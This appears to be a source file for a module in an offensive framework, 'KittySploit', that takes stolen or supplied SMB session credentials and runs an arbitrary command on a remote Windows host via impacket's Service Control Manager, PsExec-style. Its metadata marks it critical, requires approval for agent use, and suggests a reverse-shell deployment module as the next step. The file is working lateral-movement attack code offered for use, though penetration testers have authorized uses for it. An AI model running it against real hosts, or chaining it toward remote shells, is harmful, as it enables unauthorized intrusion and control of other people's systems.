#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Run a command on the remote host via SMB + Service Control Manager (impacket)."""

from kittysploit import *
from lib.protocols.smb.smb_session_mixin import SMBSessionMixin


class Module(Post, SMBSessionMixin):
    __info__ = {
        "name": "SMB Remote Command",
        "description": (
            "Execute one OS command using impacket SCM over the SMB session "
            "credentials (PsExec-style, lab / authorized only)."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.SMB,
        "tags": ["smb", "exec", "windows", "manage", "post"],
        "agent": {
            "risk": "critical",
            "approval_required": True,
            "effects": ["active_exploitation"],
            "chain": {"suggested_followups": ["post/smb/windows/deploy_reverse_shell"]},
        },
    }

    command = OptString("whoami", "Command to run via cmd.exe /c", True)
    timeout = OptInteger(30, "Wait time for service start (seconds)", False)

    def run(self):
        info = self.get_smb_connection_info()
        host = str(info.get("host") or "").strip()
        user = str(info.get("username") or "")
        password = str(info.get("password") or "")
        domain = str(info.get("domain") or "")
        port = int(info.get("port") or 445)
        if not host or not user:
            print_error("SMB session credentials required (not anonymous)")
            return False

        try:
            from lib.protocols.smb.smb_exec import exec_command
        except ImportError as exc:
            print_error(str(exc))
            return False

        cmd = str(self.command or "whoami").strip()
        print_status(f"SMB exec on {host}: {cmd}")
        try:
            rc, stdout, stderr = exec_command(
                host,
                user,
                password,
                cmd,
                domain=domain,
                port=port,
                timeout=int(self.timeout or 30),
            )
        except ImportError as exc:
            print_error(str(exc))
            return False
        except Exception as exc:
            print_error(str(exc))
            return False

        if stdout:
            print_info(stdout.strip()[:8000])
        if stderr:
            print_warning(stderr.strip()[:4000])
        print_success(f"Remote command finished (rc={rc})")
        return rc == 0